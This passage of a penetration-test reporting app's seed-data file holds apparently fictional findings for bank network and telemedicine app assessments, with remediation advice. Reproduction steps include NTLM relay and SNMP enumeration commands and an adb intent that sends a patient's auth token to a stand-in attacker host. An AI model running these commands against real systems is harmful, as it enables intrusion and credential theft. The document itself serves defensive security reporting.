              caption: 'PoC 1 — Unauthenticated download of JVM /actuator/heapdump binary',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 1 — Spring Boot Actuator Heapdump Exposure',
                'curl -I https://admin-ops.apexfinserve.internal/actuator/heapdump',
                [
                  'HTTP/2 200 OK [VULNERABLE]',
                  'Content-Type: application/octet-stream',
                  'Content-Length: 192841920 (184 MB JVM HPROF Dump)',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A05:2021 - Security Misconfiguration',
            cweId: 'CWE-215: Insertion of Sensitive Information Into Debugging Code',
            mitreAttack: 'T1552.001 - Credentials In Files',
          },
          retestHistory: [],
        },
        {
          id: 'f-adm-3',
          findingCode: 'APEX-ADM-003',
          assetName: 'admin-ops.apexfinserve.internal',
          affectedHosts: [
            {
              ipOrUrl: 'https://admin-ops.apexfinserve.internal/api/v1/settlements/approve',
              hostname: 'admin-ops.apexfinserve.internal',
              portProtocol: '443/HTTPS',
              status: 'Open',
              evidenceNote: 'Maker user can self-approve own settlement batch via API',
            },
          ],
          folderRawName: 'Maker_Checker_Self_Approval_Bypass',
          title: 'Business Logic Bypass Allowing Maker to Self-Approve High-Value Settlements',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 8.1,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'While the Angular frontend hides the "Approve Batch" button from the operator who initiated a settlement batch, the backend `/api/v1/settlements/approve` endpoint does not verify that `approver_user_id != creator_user_id`.',
          businessImpact:
            'Violation of dual-control segregation of duties (Maker-Checker), allowing a single rogue insider to initiate and approve fraudulent wire settlements.',
          stepsToReproduce:
            '1. Create settlement batch #9041 as Maker user `op_mumbai_04`.\n2. Replay `POST /api/v1/settlements/approve` with `{"batchId": 9041, "decision": "APPROVED"}` using the same Maker session token.\n3. Observe `200 OK` settlement execution.',
          remediation:
            'Enforce a hard domain invariant in the settlement service layer: throw `SelfApprovalProhibitedException` whenever `batch.getCreatedBy().equals(currentPrincipal.getUserId())`.',
          pocs: [
            {
              id: 'poc-adm-3a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Maker operator self-approving Batch #9041 via direct API replay',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 1 — Maker-Checker Segregation of Duties Bypass',
                'POST /api/v1/settlements/approve {"batchId":9041,"decision":"APPROVED"}',
                [
                  'Authenticated Principal: op_mumbai_04 (Role: MAKER)',
                  'Batch Creator: op_mumbai_04',
                  'HTTP/2 200 OK {"status":"SETTLED","amountINR":25000000} [VULNERABLE]',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A04:2021 - Insecure Design',
            cweId: 'CWE-841: Improper Enforcement of Behavioral Workflow',
            mitreAttack: 'T1078 - Valid Accounts',
          },
          retestHistory: [],
        },
      ],
    },

    // =========================================================================
    // CLIENT 1, AUDIT 3: Enterprise Network VAPT — 200 Assets (Large Scope)
    // =========================================================================
    {
      id: 'audit-apex-network-200',
      clientId: 'client-apex',
      title: 'Enterprise Network VAPT — 200 Assets',
      assessmentType: 'Network & Infrastructure',
      stage: 'Stage 1',
      currentIteration: 0,
      stage1Locked: false,
      reportVersion: 'v1.0',
      startDate: '2026-11-20',
      leadAuditor: 'Siddharth Verma, OSCP, CRTP',
      reviewerName: 'Vikramaditya Rao, CISSP',
      methodologySummary:
        'Internal & DMZ Network Penetration Testing across four /24 corporate and data-center subnets (200 live hosts) following NIST SP 800-115, PTES, and MITRE ATT&CK Enterprise framework.',
      executiveSummaryText:
        'AegisCyber assessed 200 live infrastructure assets across Core Banking, Database, Active Directory, and DMZ server tiers. Findings are consolidated both by Vulnerability (highlighting all affected IPs per finding) and by Asset/IP to enable rapid patch orchestration across large host fleets.',
      complianceSettings: {
        cvss: true,
        owasp: true,
        cweMitre: true,
        certIn: true,
        iso27001: true,
        pciDss: true,
        nist80053: true,
        soc2: false,
      },
      scopeAssets: generate200NetworkAssets(),
      iterations: [],
      findings: [
        {
          id: 'f-net-1',
          findingCode: 'APEX-NET-001',
          assetName: 'Corporate AD & File Tier Subnet (42 Hosts Affected)',
          affectedHosts: makeAffectedHosts(
            '10.40.3',
            10,
            42,
            '445/TCP (SMB)',
            'Open',
            'SMB2 Message Signing Not Required'
          ),
          folderRawName: 'SMB_Signing_Disabled_42_Hosts',
          title: 'SMB Message Signing Not Enforced Across Corporate Server Fleet (42 Hosts)',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 7.5,
          cvssVector: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'Server Message Block (SMB) packet signing is marked as "enabled but not required" across 42 Windows Server 2019 hosts in the `10.40.3.0/24` subnet. This allows an attacker on the internal network to perform NTLM relay attacks via Responder and `ntlmrelayx.py` to execute arbitrary commands as Domain Administrators.',
          businessImpact:
            'Lateral movement and privilege escalation across 42 domain-joined servers via unauthenticated NTLMv2 relay attacks.',
          stepsToReproduce:
            '1. Run `nmap -Pn -p 445 --script smb2-security-mode 10.40.3.10-51`.\n2. Confirm that 42 hosts report `Message signing enabled but not required`.\n3. Verify relay feasibility using `impacket-ntlmrelayx -tf targets.txt -smb2support`.',
          remediation:
            'Enable the Group Policy setting `Microsoft network server: Digitally sign communications (always)` across all Domain Member and Domain Controller GPOs.',
          pocs: [
            {
              id: 'poc-net-1a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — NetExec / CrackMapExec sweep confirming SMB Signing:False across 42 hosts in 10.40.3.0/24',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 1 — NetExec SMB Signing Audit (42 Vulnerable Hosts)',
                'nxc smb 10.40.3.10-51 --gen-relay-list smb_unsigned_42_hosts.txt',
                [
                  'SMB  10.40.3.10  445  SRV-3-10  Windows Server 2019 (signing:False) (SMBv1:False) [VULNERABLE]',
                  'SMB  10.40.3.11  445  SRV-3-11  Windows Server 2019 (signing:False) (SMBv1:False) [VULNERABLE]',
                  'SMB  10.40.3.12  445  SRV-3-12  Windows Server 2019 (signing:False) (SMBv1:False) [VULNERABLE]',
                  '... [+39 additional hosts in 10.40.3.13 - 10.40.3.51 written to relay target list]',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'OWASP Infrastructure Testing - Cryptographic Transport Integrity',
            cweId: 'CWE-345: Insufficient Verification of Data Authenticity',
            cveId: 'N/A (Protocol Configuration)',
            mitreAttack: 'T1557.001 - LLMNR/NBT-NS Poisoning and SMB Relay',
            certInCategory: 'Network Protocol Integrity & Authentication Hardening',
            iso27001: 'A.8.20 Networks Security',
            pciDss: 'Req 2.2.1 & Req 4.2.1 - Strong Cryptographic Session Integrity',
            nist80053: 'SC-8 Transmission Confidentiality and Integrity',
          },
          retestHistory: [],
        },
        {
          id: 'f-net-2',
          findingCode: 'APEX-NET-002',
          assetName: 'Core Banking & DMZ Subnets (18 Hosts Affected)',
          affectedHosts: [
            ...makeAffectedHosts('10.40.1', 10, 10, '22/TCP (SSH)', 'Open', 'OpenSSH_8.4p1 regreSSHion banner'),
            ...makeAffectedHosts('10.40.4', 10, 8, '22/TCP (SSH)', 'Open', 'OpenSSH_8.4p1 regreSSHion banner'),
          ],
          folderRawName: 'Outdated_OpenSSH_CVE_2024_6387_18_Hosts',
          title: 'Unpatched OpenSSH Server Vulnerable to Signal Handler Race Condition (18 Hosts)',
          severity: 'Critical',
          cvssVersion: '3.1',
          cvssScore: 8.1,
          cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'Eighteen (18) Linux servers across the Core Banking (`10.40.1.0/24`) and DMZ (`10.40.4.0/24`) segments are running an unpatched build of OpenSSH (`OpenSSH_8.7p1` without vendor backport patch) susceptible to the `sshd` SIGALRM race condition (`CVE-2024-6387` / regreSSHion) and key exchange timing side-channels.',
          businessImpact:
            'Potential unauthenticated remote code execution as `root` on critical Linux application and DMZ gateway nodes.',
          stepsToReproduce:
            '1. Run `nmap -sV -p 22 10.40.1.10-19 10.40.4.10-17`.\n2. Cross-reference package build versions via SSH banner and RPM package manifest.',
          remediation:
            'Upgrade `openssh-server` to the latest vendor-patched release (`openssh-8.7p1-38.el9_4.1` or OpenSSH 9.8p1+) and set `LoginGraceTime 0` as an immediate compensating control.',
          pocs: [
            {
              id: 'poc-net-2a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Banner enumeration across 18 Linux servers running vulnerable OpenSSH builds',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 1 — OpenSSH Vulnerability Verification (18 Hosts)',
                'nmap -Pn -sV -p 22 10.40.1.10-19 10.40.4.10-17',
                [
                  '10.40.1.10:22  open  ssh  OpenSSH 8.7p1 (Unpatched SIGALRM Race) [VULNERABLE]',
                  '10.40.1.11:22  open  ssh  OpenSSH 8.7p1 (Unpatched SIGALRM Race) [VULNERABLE]',
                  '... [18 total hosts confirmed across 10.40.1.x and 10.40.4.x]',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A06:2021 - Vulnerable and Outdated Components',
            cweId: 'CWE-362: Concurrent Execution using Shared Resource with Improper Synchronization',
            cveId: 'CVE-2024-6387 / CVE-2023-48795 (Terrapin)',
            mitreAttack: 'T1190 - Exploit Public-Facing Application',
            certInCategory: 'CERT-In Advisory CIAD-2024-0028 (OpenSSH Remote Code Execution)',
            iso27001: 'A.8.8 Management of Technical Vulnerabilities',
            pciDss: 'Req 6.3.3 - Timely Installation of Critical Security Patches',
            nist80053: 'SI-2 Flaw Remediation',
          },
          retestHistory: [],
        },
        {
          id: 'f-net-3',
          findingCode: 'APEX-NET-003',
          assetName: 'Database & DMZ Subnets (12 Hosts Affected)',
          affectedHosts: makeAffectedHosts(
            '10.40.2',
            15,
            12,
            '161/UDP (SNMP)',
            'Open',
            'SNMPv2c default community string "public" accepted'
          ),
          folderRawName: 'SNMPv2c_Default_Community_String_12_Hosts',
          title: 'SNMPv2c Agent Configured with Default Community String "public" (12 Hosts)',
          severity: 'Medium',
          cvssVersion: '3.1',
          cvssScore: 6.5,
          cvssVector: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'Twelve (12) hosts in the Database subnet respond to unencrypted SNMPv2c queries using the default community string `public`, disclosing running process tables (`hrSWRunName`), network routing tables, and installed software packages.',
          businessImpact:
            'Information disclosure of active database process command-line arguments, mounted storage paths, and network topology.',
          stepsToReproduce:
            '1. Run `onesixtyone -c community.txt 10.40.2.15-26`.\n2. Walk the MIB tree using `snmpwalk -v2c -c public 10.40.2.15 1.3.6.1.2.1.25.4.2.1.2`.',
          remediation:
            'Disable SNMPv1/v2c and migrate to SNMPv3 with `authPriv` (SHA-256 authentication + AES-128 encryption) restricted to authorized NMS polling IPs.',
          pocs: [],
          compliance: {
            owasp: 'A05:2021 - Security Misconfiguration',
            cweId: 'CWE-1392: Use of Default Credentials',
            mitreAttack: 'T1046 - Network Service Discovery',
            certInCategory: 'Insecure Network Management Protocol Configuration',
            iso27001: 'A.8.9 Configuration Management',
            pciDss: 'Req 2.2.2 - Vendor Default Credentials Removal',
            nist80053: 'CM-6 Configuration Settings',
          },
          retestHistory: [],
        },
      ],
    },

    // =========================================================================
    // CLIENT 2, AUDIT 1: NovaHealth Mobile App VAPT (100% Closed -> Final Closure)
    // =========================================================================
    {
      id: 'audit-nova-mobile',
      clientId: 'client-nova',
      title: 'Telemedicine Mobile App VAPT (Android & iOS)',
      assessmentType: 'Mobile App (Android / iOS)',
      stage: 'Closed',
      currentIteration: 2,
      stage1Locked: true,
      reportVersion: 'v3.0-FINAL-CLOSURE',
      startDate: '2026-09-10',
      stage1DeliveryDate: '2026-09-24',
      closureDate: '2026-11-18',
      leadAuditor: 'Ankit Srivastva, OSCP, eMAPT',
      reviewerName: 'Vikramaditya Rao, CISSP',
      methodologySummary:
        'Static and Dynamic Mobile Application Penetration Testing (SAST/DAST) of APK (`io.novahealth.patient` v5.4.0) and IPA builds aligned with OWASP MASVS v2.0, OWASP MASTG, and HIPAA Security Rule technical safeguards.',
      executiveSummaryText:
        'AegisCyber performed a comprehensive mobile security assessment of the NovaHealth Patient Telemedicine mobile application (Android & iOS). During Stage 1, three (3) vulnerabilities were identified across local SQLite storage encryption, SSL certificate pinning resilience, and exported Android deep-link intent receivers. Following two confirmatory retest iterations (`Retest #1` and `Retest #2`), 100% of identified vulnerabilities (3 / 3) have been remediated, verified, and marked Closed. This engagement qualifies for formal Vulnerability Closure & Safe-to-Host Clearance Certification.',
      complianceSettings: {
        cvss: true,
        owasp: true,
        cweMitre: true,
        certIn: true,
        iso27001: true,
        pciDss: false,
        nist80053: false,
        soc2: true,
      },
      scopeAssets: [
        {
          id: 'sc-nova-1',
          identifier: 'io.novahealth.patient (Android APK v5.4.0 -> v5.4.4)',
          hostname: 'play.google.com/io.novahealth.patient',
          assetType: 'Mobile Package',
          environment: 'Production',
          criticality: 'Mission Critical',
          osOrTechStack: 'Kotlin / Jetpack Compose / SQLCipher',
        },
        {
          id: 'sc-nova-2',
          identifier: 'io.novahealth.patient.ios (iOS IPA v5.4.0 -> v5.4.4)',
          hostname: 'apps.apple.com/novahealth',
          assetType: 'Mobile Package',
          environment: 'Production',
          criticality: 'Mission Critical',
          osOrTechStack: 'Swift 6 / iOS Keychain / TrustKit',
        },
      ],
      iterations: [
        {
          iterationNumber: 1,
          title: 'Stage 2 — Confirmatory Retest Iteration #1 (Build v5.4.2)',
          startedAt: '2026-10-18',
          completedAt: '2026-10-20',
          leadTester: 'Ankit Srivastva, OSCP, eMAPT',
          notes:
            'Verified SQLCipher encryption on local medical cache and AndroidManifest exported activity protections (2 findings Closed, 1 Partially Fixed).',
        },
        {
          iterationNumber: 2,
          title: 'Stage 2 — Final Confirmatory Retest Iteration #2 (Build v5.4.4)',
          startedAt: '2026-11-16',
          completedAt: '2026-11-18',
          leadTester: 'Ankit Srivastva, OSCP, eMAPT',
          notes:
            'Verified native JNI SSL pinning & Frida resilience check. All 3/3 vulnerabilities verified Closed.',
        },
      ],
      findings: [
        {
          id: 'f-nova-1',
          findingCode: 'NOVA-MOB-001',
          assetName: 'io.novahealth.patient (Android APK)',
          affectedHosts: [
            {
              ipOrUrl: 'io.novahealth.patient (/data/data/io.novahealth.patient/databases/prescriptions.db)',
              status: 'Closed',
              evidenceNote: 'Encrypted with 256-bit SQLCipher key backed by Android Keystore',
            },
          ],
          folderRawName: 'Insecure_Local_SQLite_PHI_Storage',
          title: 'Cleartext Storage of Patient Prescriptions & OAuth Refresh Tokens in Local SQLite Database',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 7.8,
          cvssVector: 'CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-10-20',
          description:
            'The offline prescription cache stored inside `/data/data/io.novahealth.patient/databases/prescriptions.db` persisted Protected Health Information (PHI) and long-lived OAuth2 refresh tokens in unencrypted SQLite tables.',
          businessImpact:
            'Exposure of sensitive patient diagnoses, prescription histories, and account tokens on rooted devices or through ADB backup extraction.',
          stepsToReproduce:
            '1. Authenticate on an Android test device and view recent prescriptions.\n2. Pull `/data/data/io.novahealth.patient/databases/prescriptions.db` via ADB.\n3. Run `sqlite3 prescriptions.db "SELECT * FROM patient_tokens;"` and observe cleartext refresh tokens.',
          remediation:
            'Migrate the Room database to SQLCipher with an AES-256 key wrapped inside the hardware-backed Android Keystore (`EncryptedSharedPreferences` for token storage).',
          pocs: [
            {
              id: 'poc-nova-1a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'Stage 1 PoC 1 — Cleartext PHI and refresh_token inside prescriptions.db',
              dataUrl: makeTerminalSvgDataUrl(
                'Stage 1 PoC — Unencrypted SQLite PHI Database',
                'sqlite3 prescriptions.db "SELECT patient_name, diagnosis, refresh_token FROM cache;"',
                [
                  'Arjun Sharma | ICD-10: E11.9 | rt_live_99182736152aa81b [VULNERABLE]',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'MASVS-STORAGE-1: The app securely stores sensitive data',
            cweId: 'CWE-312: Cleartext Storage of Sensitive Information',
            mitreAttack: 'T1409 - Access Stored Application Data',
            certInCategory: 'Mobile Data-at-Rest Protection',
            iso27001: 'A.8.24 Use of Cryptography',
            soc2: 'CC6.1 & CC6.7 - Confidentiality of Protected Health Information',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-10-20',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks:
                'Verified SQLCipher AES-256 encryption on `prescriptions.db` in APK v5.4.2. Attempting to open the file with standard `sqlite3` fails with `file is not a database` (high entropy encrypted header).',
              pocs: [
                {
                  id: 'poc-nova-1-rt1',
                  orderNumber: 1,
                  filename: '1.png',
                  caption: 'Retest #1 Closure PoC — SQLCipher encrypted database verified',
                  dataUrl: makeTerminalSvgDataUrl(
                    'Retest #1 Closure PoC — SQLCipher Verification',
                    'sqlite3 prescriptions.db ".tables"',
                    [
                      'Error: file is not a database (Encrypted SQLCipher v4 container) [FIXED]',
                    ],
                    '#16a34a'
                  ),
                },
              ],
            },
          ],
        },
        {
          id: 'f-nova-2',
          findingCode: 'NOVA-MOB-002',
          assetName: 'io.novahealth.patient (Android APK)',
          affectedHosts: [
            {
              ipOrUrl: 'io.novahealth.patient (AndroidManifest.xml — DeepLinkConsultActivity)',
              status: 'Closed',
              evidenceNote: 'android:exported="false" and strict host signature verification enforced',
            },
          ],
          folderRawName: 'Exported_Activity_WebView_Token_Theft',
          title: 'Exported Deep-Link Activity Allows Arbitrary WebView URL Loading with Auth Headers',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 8.1,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-10-20',
          description:
            'The `DeepLinkConsultActivity` component was declared with `android:exported="true"` and loaded an unvalidated `url` extra string into an internal WebView that automatically attached the user’s `X-Nova-Auth-Token` header.',
          businessImpact:
            'A malicious link or third-party app on the device can trigger an intent that exfiltrates the patient’s active bearer token to an attacker-controlled domain.',
          stepsToReproduce:
            '1. Invoke `adb shell am start -n io.novahealth.patient/.ui.DeepLinkConsultActivity --es url "https://attacker.example.com/collect"`.\n2. Observe `X-Nova-Auth-Token` transmitted in the outbound HTTP request headers.',
          remediation:
            'Enforce a strict HTTPS origin allowlist (`*.novahealth.io`) prior to calling `webView.loadUrl()` and never attach authentication headers to non-allowlisted origins.',
          pocs: [],
          compliance: {
            owasp: 'MASVS-PLATFORM-1: Secure IPC & WebView Configuration',
            cweId: 'CWE-926: Improper Export of Android Application Components',
            mitreAttack: 'T1437 - Application Layer Protocol',
            certInCategory: 'Mobile Inter-Process Communication Vulnerability',
            iso27001: 'A.8.28 Secure Coding',
            soc2: 'CC6.6 - Boundary Protection',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-10-20',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks:
                'Verified strict URI host validation in `DeepLinkValidator.kt`. External origins are blocked and logged.',
              pocs: [],
            },
          ],
        },
        {
          id: 'f-nova-3',
          findingCode: 'NOVA-MOB-003',
          assetName: 'io.novahealth.patient.ios & Android',
          affectedHosts: [
            {
              ipOrUrl: 'io.novahealth.patient (OkHttp CertificatePinner & iOS URLSession)',
              status: 'Closed',
              evidenceNote: 'SPKI SHA-256 pinning + native integrity verification active in v5.4.4',
            },
          ],
          folderRawName: 'Missing_SSL_Certificate_Pinning_MitM',
          title: 'Absence of Public Key Certificate Pinning & Root/Frida Hook Detection',
          severity: 'Medium',
          cvssVersion: '3.1',
          cvssScore: 5.9,
          cvssVector: 'CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-11-18',
          description:
            'The mobile client relied solely on the device OS trust store without SPKI SHA-256 public key pinning, allowing trivial interception of API traffic using a user-installed proxy CA certificate.',
          businessImpact:
            'Facilitates man-in-the-middle inspection and reverse-engineering of proprietary telemedicine signaling APIs on compromised networks or instrumented devices.',
          stepsToReproduce:
            '1. Configure Burp Suite proxy listener and install User CA on the test device.\n2. Launch NovaHealth v5.4.0 and observe full TLS traffic decryption without certificate pinning errors.',
          remediation:
            'Implement SPKI SHA-256 leaf and backup intermediate certificate pinning via OkHttp `CertificatePinner` / iOS `TrustKit` coupled with runtime instrumentation checks.',
          pocs: [],
          compliance: {
            owasp: 'MASVS-NETWORK-2: The app performs identity pinning for remote endpoints',
            cweId: 'CWE-295: Improper Certificate Validation',
            mitreAttack: 'T1557 - Adversary-in-the-Middle',
            certInCategory: 'Transport Layer Pinning & Mobile Hardening',
            iso27001: 'A.8.24 Use of Cryptography',
            soc2: 'CC6.7 - Transmission Encryption',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-10-20',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Partially Fixed',
              testerRemarks:
                'Pinning added on Android OkHttp client, but iOS WebRTC signaling client still accepted system proxy certificates.',
              pocs: [],
            },
            {
              iterationNumber: 2,
              date: '2026-11-18',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks:
                'Verified SPKI SHA-256 certificate pinning across both Android and iOS builds (v5.4.4). Proxy interception fails with `SSLPeerUnverifiedException: Certificate pinning failure`.',
              pocs: [
                {
                  id: 'poc-nova-3-rt2',
                  orderNumber: 1,
                  filename: '1.png',
                  caption: 'Retest #2 Closure PoC — Certificate pinning aborting untrusted proxy handshake',
                  dataUrl: makeTerminalSvgDataUrl(
                    'Retest #2 Closure PoC — SPKI Certificate Pinning Verified',
                    'adb logcat -s OkHttpClient TrustKit',
                    [
                      'javax.net.ssl.SSLPeerUnverifiedException: Certificate pinning failure!',
                      'Peer certificate chain rejected for api.novahealth.io [FIXED & CLOSED]',
                    ],
                    '#16a34a'
                  ),
                },
              ],
            },
          ],
        },
      ],
    },
  ],
  library: [
    {
      id: 'lib-1',
      title: 'Broken Object Level Authorization (BOLA / IDOR)',
      category: 'API Security',
      severity: 'Critical',
      cvssVersion: '3.1',
      cvssScore: 9.1,
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
      description:
        'The API endpoint relies on client-supplied resource identifiers without verifying resource ownership against the authenticated security context.',
      businessImpact:
        'Horizontal and vertical unauthorized access to sensitive tenant records, PII, and financial transactions.',
      remediation:
        'Enforce centralized resource-level authorization checks binding every query to the authenticated principal UUID (`owner_id = current_user.id`) and use non-sequential UUIDv4 identifiers.',
      compliance: {
        owasp: 'API1:2023 - Broken Object Level Authorization',
        cweId: 'CWE-639: Authorization Bypass Through User-Controlled Key',
        mitreAttack: 'T1213 - Data from Information Repositories',
        iso27001: 'A.8.3 Information Access Restriction',
        pciDss: 'Req 7.2.2 - Least Privilege Access Assignment',
      },
    },
    {
      id: 'lib-2',
      title: 'SMB Message Signing Not Required (NTLM Relay Exposure)',
      category: 'Network & Infrastructure',
      severity: 'High',
      cvssVersion: '3.1',
      cvssScore: 7.5,
      cvssVector: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
      description:
        'SMB server message signing is not mandatory on the target Windows host, permitting adversary-in-the-middle NTLMv2 authentication relay attacks.',
      businessImpact:
        'Unauthorized command execution, share enumeration, and Active Directory lateral movement.',
      remediation:
        'Enforce Group Policy `Microsoft network server: Digitally sign communications (always)` Set to Enabled across all organizational units.',
      compliance: {
        owasp: 'OWASP Infrastructure - SMB Hardening',
        cweId: 'CWE-345: Insufficient Verification of Data Authenticity',
        mitreAttack: 'T1557.001 - LLMNR/NBT-NS Poisoning and SMB Relay',
        iso27001: 'A.8.20 Networks Security',
        nist80053: 'SC-8 Transmission Confidentiality and Integrity',
      },
    },
    {
      id: 'lib-3',
      title: 'Server-Side Request Forgery (SSRF) to Cloud Instance Metadata Service',
      category: 'Cloud & Config Review',
      severity: 'Critical',
      cvssVersion: '3.1',
      cvssScore: 9.6,
      cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N',
      description:
        'An outbound URL fetching service fails to restrict requests to internal RFC 1918 and link-local cloud metadata addresses (`169.254.169.254`).',
      businessImpact:
        'Exfiltration of cloud IAM instance profile credentials, enabling full takeover of cloud storage, databases, and compute workloads.',
      remediation:
        'Mandate IMDSv2 session tokens (`HttpTokens=required`, hop limit 1) and implement DNS-rebinding-resistant IP allowlisting on outbound HTTP sockets.',
      compliance: {
        owasp: 'A10:2021 - Server-Side Request Forgery (SSRF)',
        cweId: 'CWE-918: Server-Side Request Forgery',
        mitreAttack: 'T1552.005 - Cloud Instance Metadata API',
        iso27001: 'A.8.23 Web Filtering & Cloud Hardening',
        pciDss: 'Req 6.2.4 - SSRF Prevention',
      },
    },
  ],
};
